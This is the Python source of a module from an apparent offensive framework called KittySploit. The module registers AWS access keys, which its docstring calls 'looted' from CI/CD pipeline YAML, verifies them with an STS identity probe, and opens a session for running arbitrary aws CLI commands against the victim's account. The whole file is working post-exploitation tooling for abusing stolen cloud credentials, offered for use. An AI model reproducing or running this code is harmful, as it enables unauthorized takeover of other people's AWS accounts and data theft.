#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
AWS API credentials BIND listener — local operator-side execution with looted keys.

Use after CI/CD scans surface AKIA/static keys in pipeline YAML. Post modules run
``aws`` CLI locally via ``cmd_execute`` (same path as SQS command executor sessions).
"""

from __future__ import annotations

from typing import Any, Dict, Optional

from kittysploit import *
from lib.protocols.aws.local_executor import LocalAwsExecutor


class Module(Listener):
    __info__ = {
        "name": "AWS API credentials (local BIND)",
        "description": (
            "Register an AWS session using explicit access keys and execute API/CLI "
            "commands from the operator workstation (no SQS implant required)."
        ),
        "author": "KittySploit Team",
        "version": "1.0.0",
        "handler": Handler.BIND,
        "session_type": SessionType.AWS,
        "protocol": "aws_api",
        "references": [
            "https://docs.aws.amazon.com/IAM/latest/UserGuide/id_credentials_access-keys.html",
        ],
    }

    aws_access_key_id = OptString("", "AWS access key ID (AKIA…)", True)
    aws_secret_access_key = OptString("", "AWS secret access key", True)
    aws_session_token = OptString("", "Optional session token", False)
    aws_region = OptString("us-east-1", "Default AWS region", False)
    command_timeout = OptInteger(120, "Command timeout (seconds)", False, advanced=True)

    def run(self):
        access_key = str(self.aws_access_key_id or "").strip()
        secret = str(self.aws_secret_access_key or "")
        region = str(self.aws_region or "us-east-1").strip()
        session_token = str(self.aws_session_token or "").strip()

        if not access_key or not secret:
            print_error("AWS access key id and secret access key are required")
            return False

        executor = LocalAwsExecutor(
            access_key,
            secret,
            session_token=session_token,
            region=region,
        )
        print_status(f"Probing STS with key {access_key[:8]}… in {region}")
        identity = executor.caller_identity()
        if not identity:
            probe = executor.execute_command("aws sts get-caller-identity --output json")
            print_error(f"STS probe failed: {probe.get('error') or probe.get('output')}")
            return False

        account = str(identity.get("Account") or "local")
        arn = str(identity.get("Arn") or "")
        print_success(f"AWS identity OK — {arn or account}")

        target = f"aws-api-{account}"
        additional_data = {
            "aws_access_key_id": access_key,
            "aws_secret_access_key": secret,
            "aws_session_token": session_token,
            "aws_region": region,
            "local_aws": True,
            "command_executor": True,
            "connection_type": "aws_api_local",
            "identity": identity,
            "handler": "bind",
            "session_type": "aws",
        }
        return (executor, target, 0, additional_data)

    def execute_command(self, command: str, timeout: Optional[int] = None) -> Dict[str, Any]:
        if not command or not str(command).strip():
            return {"output": "", "status": 0, "error": ""}
        tout = int(timeout or getattr(self, "command_timeout", 120) or 120)
        if hasattr(self.command_timeout, "value"):
            tout = int(timeout or self.command_timeout.value or tout)
        for conn in (getattr(self, "_session_connections", None) or {}).values():
            if isinstance(conn, LocalAwsExecutor):
                return conn.execute_command(command, timeout=tout)
            if hasattr(conn, "execute_command"):
                return conn.execute_command(command, timeout=tout)
        return {
            "output": "",
            "status": 1,
            "error": "No local AWS executor bound to this listener",
        }